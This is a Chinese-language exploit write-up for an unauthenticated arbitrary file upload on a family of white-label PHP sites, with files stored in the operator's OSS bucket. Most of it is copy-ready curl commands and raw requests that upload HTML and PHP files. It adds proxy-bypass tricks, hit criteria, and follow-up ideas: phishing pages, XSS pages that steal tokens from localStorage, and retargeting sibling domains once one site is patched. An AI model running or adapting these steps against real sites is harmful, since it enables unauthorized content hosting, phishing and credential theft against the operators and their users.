# 白牌站群 POST /api/upload/upload 未鉴权任意文件上传（落地官方 OSS 桶）

## 一、原理与前提
站点为 PHP 自研 MVC，路由形如 `/api/<Controller>/<action>`。`Upload` 控制器的 `upload` 方法**未挂统一鉴权中间件**，
匿名（无 Cookie / 无 Authorization）即受理 multipart 上传；服务端**不校验扩展名**（png / html / php 全部接收），
文件由后端直接写入官方阿里云 OSS 桶，接口回显桶内公网直链，并可按上传时的对象扩展名（→ Content-Type）公网回读。
同站其余控制器（user / Workbench / Message 等）正确返回 401，说明属**定向漏挂鉴权**而非全站裸奔。
同一套源码多白牌域名共用源站（例：203.0.113.150 上的 e.target85.example.com / e.target82.example.com），换域名/换 IP 通常同效。

前提：
- 无需任何账号 / Cookie / Token，公网直连即可；
- 若本机 DNS 被 fake-ip / 代理劫持（返回 SPA 外壳或 502），必须绕过代理直连源站 IP：
 `--noproxy '*'` + `--resolve <域名>:443:<源站IP>`。

## 二、入口线索（可选，先找接口）
前端 bundle 里搜上传定义，常见形如：
```
UploadImage: s("api/upload/upload","POST")
```
grep 前端 assets/*.js 里的 `upload/upload` / `UploadImage` 即可定位真实路径。

## 三、复现命令（bash + curl）
```bash
DOMAIN=e.target85.example.com # 换成目标白牌域名
IP=203.0.113.150 # 换成其真实源站 IP（可先 nslookup / 从证书/跳转推）
C="curl -sk --noproxy '*' --resolve $DOMAIN:443:$IP --max-time 20 \
 -A 'Mozilla/5.0'"

# 1) 基线：匿名上传一个 html，确认拿到 OSS 直链
printf '<h1>artex-poc-20261109</h1>' > p.html
$C -F "file=@p.html;filename=p.html;type=text/html" "https://$DOMAIN/api/upload/upload"
# 期望: HTTP 200 {"code":200,"message":"上传成功","data":"https://<bucket>.oss-cn-hangzhou.target133.example.com/uploads/<yyyymmdd>/<md5>.html"}

# 2) 扩展名不校验：上传 .php（OSS 静态，不执行）
printf '<?php echo "ARTEX_OK";?>' > p.php
$C -F "file=@p.php;filename=p.php;type=application/x-php" "https://$DOMAIN/api/upload/upload"
# 期望: 200，data 直链扩展名原样为 .php

# 3) 公网回读直链，确认按原 Content-Type 渲染
URL='<上一步返回的 data>'
curl -sk --noproxy '*' -D - "$URL"
# 期望: HTTP/1.1 200 OK / Content-Type: text/html / 正文原样
```

原始请求形：
```http
POST /api/upload/upload HTTP/1.1
Host: e.target85.example.com
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="p.html"
Content-Type: text/html

<h1>artex-poc-20261109</h1>
--X--
```

## 四、命中判据
1. 响应 `code=200` 且 `data` 为 `https://<bucket>.oss-*.target134.example.com/uploads/<date>/<hash>.<ext>` 形式的公网直链；
2. 该直链匿名 GET 返回 200，**Content-Type 与提交时一致**（text/html 即按 HTML 渲染、原文回显）；
3. **扩展名对照**：`.html` 与 `.php` 均被接收且扩展名原样保留 → 证明无白名单；
4. **对照组**（证明是定向漏挂而非全站裸奔）：匿名 POST `/api/upload/image`（缺参数）或其它业务接口应报错/401，
 而 `/api/upload/upload` 仍 200 成功。

## 五、影响面与后续方向
- 匿名向官方 OSS 桶无限制投放任意内容：可托管钓鱼页 / 冒充官方域名的落地页；
- 存储型 XSS（output encoding validation）载体：若桶站同源或经 CDN 映射到同源域，可作为投递页读取 localStorage
 凭据（该站群前端常把 token 存 localStorage），需先确认 OSS 直链与业务域是否同源/CNAME；
- 资源占用 / 品牌信誉面；
- 与同站群 Danmaku 系列漏挂鉴权接口（withdrawals/commissions/distributors）同属一个鉴权缺失面。

## 六、失败排查
- 返回 HTML / SPA 外壳或 502 → 走了代理或 Host/SNI 不对，改 `--noproxy '*' --resolve` 直连源站；
- 404 → 该实例路径前缀不同，试 `/api.php?...` 或前端 bundle 里确认的真实路径；
- 401 / 需登录 → 该白牌站已补鉴权中间件；换同源码其它白牌域名试，或改用已登录会话；
- 上传 200 但直链 404 → 桶权限被收紧或对象延迟，稍等重试 / 换 bucket 前缀；
- `code!=200` 带具体错误（如「文件类型不允许」）→ 该实例已加扩展名白名单，改试同源 XSS 载体或其它上传点。
